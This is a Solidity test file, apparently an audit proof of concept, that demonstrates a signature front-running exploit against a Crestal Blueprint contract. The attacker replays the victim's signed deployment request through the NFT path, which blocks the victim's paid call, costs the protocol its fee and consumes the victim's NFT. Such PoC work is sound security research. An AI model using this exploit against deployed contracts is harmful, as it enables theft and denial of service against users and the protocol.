// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_558_L03_r3 is ExhibitHarness {
    MockERC721 nft;
    address victim;
    address attacker;
    uint256 constant VICTIM_PK = 0xA11CE;
    uint256 constant ATTACKER_PK = 0xB0B;
    bytes32 constant TEST_PROJECT_ID = bytes32(uint256(0x1234));
    string constant PROPOSAL = "base64Proposal";
    string constant SERVER_URL = "app.crestal.network";
    uint256 constant TOKEN_ID = 1;
    uint256 constant COST = 100e18;

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        attacker = vm.addr(ATTACKER_PK);

        _victim(victim);
        _attacker(attacker);
        _protocol(blueprint.feeCollectionWalletAddress());
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);
        _impact("protocol_loss_amount", COST);
        _impact("dos_blocked", 1);

        _setup();

        bytes32 digest = blueprint.getRequestDeploymentDigest(TEST_PROJECT_ID, PROPOSAL, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Attacker front-runs using the same signature but the NFT (zero-token) path
        vm.prank(attacker);
        (bool attackerOk,) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)",
                TEST_PROJECT_ID, PROPOSAL, address(0), SERVER_URL, sig, TOKEN_ID
            )
        );
        assertTrue(attackerOk, "attacker call failed");

        // Victim's intended paid call now reverts because projectId already exists
        vm.prank(victim);
        (bool victimOk,) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithTokenWithSig(bytes32,string,address,string,address,bytes)",
                TEST_PROJECT_ID, PROPOSAL, address(0), SERVER_URL, address(mockToken), sig
            )
        );
        assertFalse(victimOk, "victim call should revert");

        // Protocol lost the fee and victim's NFT was consumed without intent
        assertEq(mockToken.balanceOf(blueprint.feeCollectionWalletAddress()), 0, "protocol should have lost fee");
        assertEq(uint8(blueprint.nftTokenIdMap(TOKEN_ID)), 2, "victim NFT should be consumed");
    }

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        nft.mint(victim, TOKEN_ID);
        mockToken.mint(victim, COST);
        vm.prank(victim);
        mockToken.approve(address(blueprint), COST);
    }
}

